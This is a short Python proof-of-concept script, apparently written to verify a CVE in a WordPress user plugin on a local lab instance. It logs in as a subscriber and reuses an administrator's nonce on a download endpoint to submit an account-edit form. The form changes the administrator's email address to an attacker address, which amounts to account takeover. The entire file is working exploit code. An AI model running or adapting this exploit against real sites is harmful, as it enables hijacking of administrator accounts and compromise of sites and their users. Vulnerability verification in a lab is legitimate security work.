import http.cookiejar, re, sys, urllib.error, urllib.parse, urllib.request, subprocess
sys.path.insert(0, '.')
import verify_cve as V

B = "http://127.0.0.1:8095"
NONCE_ADMIN = sys.argv[1]

def login(u, p):
    cj = http.cookiejar.CookieJar()
    op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    op.addheaders = [("User-Agent", "Mozilla/5.0")]
    op.open(B + "/wp-login.php", timeout=20)
    op.open(B + "/wp-login.php", data=urllib.parse.urlencode({
        "log": u, "pwd": p, "wp-submit": "Log In",
        "redirect_to": B + "/wp-admin/", "testcookie": "1"}).encode(), timeout=25)
    return op, "; ".join(f"{c.name}={c.value}" for c in cj)

def post(op, path, fields, ck):
    req = urllib.request.Request(B + path, data=urllib.parse.urlencode(fields).encode(), method="POST")
    for k, v in (("Cookie", ck), ("User-Agent", "Mozilla/5.0"),
                 ("Referer", B + "/um-download/"), ("Origin", B)):
        req.add_header(k, v)
    try:
        r = op.open(req, timeout=25)
        return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")

op, ck = login("sub1", "subpass1")
print("logged in as sub1:", "wordpress_logged_in" in ck)
# URL UM download untuk ADMIN (user 1) dengan nonce sah admin
url = f"/um-download/4/lab_file/1/{NONCE_ADMIN}/"
# payload account submit: ubah email
for email in ("attacker-96451@lab.local",):
    st, body = post(op, url, {
        "_um_account": "1", "um_action": "edit", "form_id": "4",
        "user_email": email, "_wpnonce": NONCE_ADMIN,
    }, ck)
    print("bypass", st, len(body), body[:150].replace("\n", " "))
